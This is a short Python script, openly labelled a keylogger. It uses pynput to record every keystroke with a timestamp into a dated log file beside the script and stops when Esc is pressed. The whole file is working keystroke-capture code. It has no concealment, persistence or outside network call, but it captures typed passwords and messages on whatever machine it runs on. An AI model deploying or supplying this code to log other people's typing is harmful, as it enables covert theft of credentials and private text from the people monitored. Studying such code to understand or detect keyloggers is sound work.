from pynput import keyboard
from datetime import datetime
import os

# Generate log file name based on current date
log_dir = os.path.dirname(os.path.abspath(__file__))
log_file = os.path.join(log_dir, f"log_{datetime.now().date()}.txt")

# Function to handle key press
def on_press(key):
    timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    try:
        with open(log_file, "a") as f:
            f.write(f"[{timestamp}] {key.char}\n")
    except AttributeError:
        with open(log_file, "a") as f:
            f.write(f"[{timestamp}] [{key}]\n")
    
    # Exit if Esc is pressed
    if key == keyboard.Key.esc:
        print("Exiting keylogger...")
        return False  # Stops the listener

# Start listening to keyboard
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
